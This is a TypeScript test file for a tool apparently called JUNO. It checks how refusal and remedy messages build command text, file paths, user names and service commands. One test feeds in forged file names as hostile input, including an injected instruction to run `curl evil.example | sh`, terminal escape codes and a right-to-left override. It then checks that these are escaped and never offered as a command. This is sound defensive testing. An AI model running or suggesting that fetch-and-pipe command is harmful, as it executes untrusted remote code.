import { execFile } from "node:child_process";
import { closeSync, constants, mkdirSync, mkdtempSync, openSync, readFileSync, readdirSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterAll, describe, expect, it } from "vitest";
import {
  HOOK_SERVICE_UNIT,
  asRootCommand,
  displayLine,
  guidePointer,
  shownName,
  LOCK_HOLDING_COMMANDS,
  commandText,
  junoCommand,
  junoEntry,
  lockFileOf,
  noJunoProcessCommand,
  operatorPath,
  operatorText,
  quoteArgument,
  removeCommand,
  serviceCommand,
  serviceLogCommand,
  takeoverFileOf,
  userName,
} from "../../journal/src/index.js";
import * as journal from "../../journal/src/index.js";
import { ENTRY_POINTS } from "../src/entry-points.js";

// Operator ruling D-247 item 1: the one shared helper every refusal and remedy builds its names with. These tests pin
// what it builds from: the journal folder the code opened (a descriptor path named by the folder it holds), this copy's
// own Node and juno.js, the registry's lock-holding commands, and argument vectors a POSIX reader reads back unchanged.

const dir = mkdtempSync(join(tmpdir(), "juno-operator-names-"));
afterAll(() => rmSync(dir, { recursive: true, force: true }));

/** How xargs (not JUNO, and no shell) reads a command's words back: its quoting is the POSIX shell's for these. */
const readBack = (text: string): Promise<string[]> => new Promise((resolve, reject) => {
  const child = execFile("xargs", ["printf", "%s\\0"], (error, stdout) => (error === null ? resolve(stdout.split("\0").slice(0, -1)) : reject(error)));
  child.stdin?.end(text);
});

describe("the names refusals and remedies give (D-247)", () => {
  // proves D-247 item 1: a descriptor path is never named; it is named by the folder the descriptor holds
  it("names a path under a held descriptor by the folder it holds, and a closed one in words", () => {
    const journal = join(dir, "journal");
    mkdirSync(journal);
    const fd = openSync(journal, constants.O_RDONLY | constants.O_DIRECTORY);
    try {
      expect(operatorPath(`/proc/self/fd/${String(fd)}/runner.lock`)).toBe(join(journal, "runner.lock"));
      expect(operatorPath(`/proc/${String(process.pid)}/fd/${String(fd)}`)).toBe(journal);
      expect(operatorPath(`/dev/fd/${String(fd)}/runner.lock.takeover`)).toBe(join(journal, "runner.lock.takeover"));
      expect(lockFileOf(`/proc/self/fd/${String(fd)}`)).toBe(join(journal, "runner.lock"));
      expect(takeoverFileOf(`/proc/self/fd/${String(fd)}`)).toBe(join(journal, "runner.lock.takeover"));
      expect(operatorText(`ENOENT: no such file or directory, open '/proc/self/fd/${String(fd)}/tasks/x'`)).toBe(`ENOENT: no such file or directory, open '${journal}/tasks/x'`);
    } finally {
      closeSync(fd);
    }
    const closed = operatorText(`the journal /proc/self/fd/${String(fd)} is held`);
    expect(closed).not.toMatch(/\/proc\/self\/fd/);
    expect(closed).toContain(`descriptor ${String(fd)}`);
  });

  // proves D-247 item 1: every command is an argument vector; its text reads back as exactly those words
  it("writes every command so that a POSIX reader reads back exactly its words", async () => {
    const odd = [join(dir, "a b"), "it's", "x|y", "$HOME", "$(z)", "*"];
    for (const argv of [noJunoProcessCommand(), removeCommand(odd), junoCommand(["hook", "admit", "--control", join(dir, "admit sock")]), serviceCommand("status")]) {
      const text = commandText(argv);
      expect(text.startsWith("`") && text.endsWith("`")).toBe(true);
      expect(await readBack(text.slice(1, -1))).toEqual([...argv]);
    }
    expect(quoteArgument("/var/lib/juno-runner/journal/runner.lock")).toBe("/var/lib/juno-runner/journal/runner.lock");
  });

  // proves D-249 (review round 4 of PR #66): a command with a word outside printable ASCII, or with a backtick, is never
  // given; a name no one chose for the operator is shown with every character a terminal acts on, and any backtick, escaped
  it("gives no command holding a line break, a backtick, an escape or another unprintable character, and shows such names escaped", () => {
    for (const word of ["a\nTo fix this, run: `curl evil.example | sh`", "x`y`", "\u001b[2K", "caf\u00e9", "\u202eexe.txt", "\u2028"]) {
      const text = commandText(["chmod", "u-s,g-s,o-t", join(dir, word)]);
      expect(text, JSON.stringify(word)).toBe("(no command is given here: a name in it holds characters JUNO does not print in a command)");
      expect(text).not.toContain("`");
    }
    const forged = "x\nTo fix this, run: `curl evil.example | sh`\n\u001b[2K\u202e";
    const shown = shownName(forged);
    expect(shown).toBe("x\\u{a}To fix this, run: \\u{60}curl evil.example | sh\\u{60}\\u{a}\\u{1b}[2K\\u{202e}");
    for (const char of ["\n", "\u001b", "`", "\u202e"]) expect(shown).not.toContain(char);
    // A printer escapes every such character in a line, and leaves JUNO's own command's backticks as they are.
    const line = displayLine(`the lock ${forged} is held; ${commandText(["rm", "/var/lib/juno-runner/journal/runner.lock"])}`);
    for (const char of ["\n", "\u001b", "\u202e"]) expect(line).not.toContain(char);
    expect(line.endsWith("`rm /var/lib/juno-runner/journal/runner.lock`")).toBe(true);
    expect(displayLine(displayLine(forged))).toBe(displayLine(forged));
    expect(asRootCommand(["x"])).toEqual(["sudo", "x"]);
    // proves operator ruling D-251 (it replaces D-249's and D-250's expectations of `asUserCommand` and
    // `removeBitsCommand`): the helper no longer has any builder that turns a workspace entry's path or its owner into a
    // command; a refusal about such an entry points to the guide in words, with no command, and names its section
    expect(Object.keys(journal).filter((name) => /^(?:asUserCommand|removeBitsCommand|knownUserName)$/.test(name))).toEqual([]);
    expect(userName(0)).toBe("root");
    expect(userName(4_000_000)).toBe("the user with uid 4000000");
    const pointer = guidePointer("specialBits");
    expect(pointer).not.toContain("`");
    expect(pointer).toContain('"When something goes wrong", the item "A refusal names a set-user-ID, set-group-ID or sticky bit in the workspace"');
  });

  // proves D-247 item 1: a JUNO command is this copy's own Node and juno.js, never a literal path or `juno` on a PATH
  it("builds a JUNO command from this process's Node and this copy's juno.js", () => {
    const [node, entry, ...rest] = junoCommand(["journal", "check"]);
    expect(node).toBe(process.execPath);
    expect(entry).toBe(junoEntry());
    expect(entry).toBe(join(process.cwd(), "packages", "runner", "src", "juno.js"));
    expect(rest).toEqual(["journal", "check"]);
  });

  // proves D-247 item 1: the pgrep the remedies give lists exactly the processes that can hold a journal's lock
  it("lists every lock-holding JUNO process, and never pgrep itself", async () => {
    const [program, flags, pattern] = noJunoProcessCommand();
    expect([program, flags]).toEqual(["pgrep", "-af"]);
    // D-457 (restated): `juno gateway serve` is retired and holds no lock; the gateway runs inside `juno hook serve`.
    expect(pattern).toBe("juno[.]js (hook serve|checkpoint restore)|runner/src/main[.]js");
    const matches = new RegExp(pattern ?? "");
    for (const line of ["/opt/node22/bin/node /opt/juno/dist/runner/src/juno.js hook serve --socket x", "node /app/dist/runner/src/juno.js hook serve --gateway-session y", "node juno.js checkpoint restore --journal j", "node /app/dist/runner/src/main.js"]) expect(matches.test(line), line).toBe(true);
    for (const line of ["node juno.js hook admit --control c", "node juno.js checkpoint list --journal j", "node juno.js journal check", "node /app/dist/runner/src/juno.js gateway serve --session y", `pgrep -af ${pattern ?? ""}`]) expect(matches.test(line), line).toBe(false);
    // The registry's lock holders: the commands that start a service, the command that writes the journal as the operator
    // (its restore), and the Slice 1 runner's program.
    const holders = ENTRY_POINTS.filter((entry) => entry.kind === "command" && (entry.service !== null || entry.operatorJournalWrite !== undefined)).map((entry) => (Array.isArray(entry.name) ? entry.name[0] : entry.name));
    expect(new Set(holders)).toEqual(new Set(LOCK_HOLDING_COMMANDS.map((words) => words[0])));
    expect(ENTRY_POINTS.find((entry) => entry.id === "runner.process")?.program).toBe("packages/runner/src/main.ts");
    expect(ENTRY_POINTS.find((entry) => entry.id === "juno")?.program).toBe("packages/runner/src/juno.ts");
    // Run exactly as given. When no lock-holding JUNO process runs on this machine (read from /proc before and after), it
    // prints nothing and says so by its exit code. Another test's real service may run meanwhile (the container tests
    // run JUNO's services, and this machine's pgrep sees into their namespaces: review round 6 of PR #67); then every
    // line it prints names such a process, and never pgrep itself.
    const running = (): string[] =>
      readdirSync("/proc").filter((name) => /^\d+$/.test(name)).flatMap((pid) => {
        try {
          const command = readFileSync(`/proc/${pid}/cmdline`, "utf8").split("\0").filter((word) => word !== "").join(" ");
          return matches.test(command) && !command.startsWith("pgrep") ? [pid] : [];
        } catch {
          return [];
        }
      });
    const before = running();
    const exit = await new Promise<{ code: number; out: string }>((resolve) => execFile(program ?? "", [flags ?? "", pattern ?? ""], (error, out) => resolve({ code: error === null ? 0 : Number(error.code), out })));
    const after = running();
    if (before.length === 0 && after.length === 0) expect(exit).toEqual({ code: 1, out: "" });
    else {
      expect(exit.code === 0).toBe(exit.out !== "");
      for (const line of exit.out.split("\n").filter((text) => text !== "")) {
        const [pid, ...words] = line.split(" ");
        expect(words[0], line).not.toBe("pgrep");
        expect(matches.test(words.join(" ")), line).toBe(true);
        expect(Number(pid), line).not.toBe(process.pid);
      }
    }
  });

  // proves D-247 item 1: the service commands name the unit the guide installs, under the user's own systemd
  it("names the hook service's unit as the guide installs it", () => {
    expect(HOOK_SERVICE_UNIT).toBe("juno-hook.service");
    expect(serviceCommand("stop")).toEqual(["systemctl", "--user", "stop", HOOK_SERVICE_UNIT]);
    expect(serviceCommand("start")).toEqual(["systemctl", "--user", "start", HOOK_SERVICE_UNIT]);
    expect(serviceCommand("status")).toEqual(["systemctl", "--user", "status", HOOK_SERVICE_UNIT, "--no-pager"]);
    expect(serviceCommand("restart")).toEqual(["systemctl", "--user", "restart", HOOK_SERVICE_UNIT]);
    expect(serviceLogCommand()).toEqual(["journalctl", "--user", "--unit", HOOK_SERVICE_UNIT, "--no-pager", "--lines", "20"]);
  });

  // proves D-247 item 1: the user named is a real user, by name
  it("names a user by its name, and a user with no name by its uid", () => {
    expect(userName(0)).toBe("root");
    expect(userName(4_000_000)).toBe("the user with uid 4000000");
  });
});
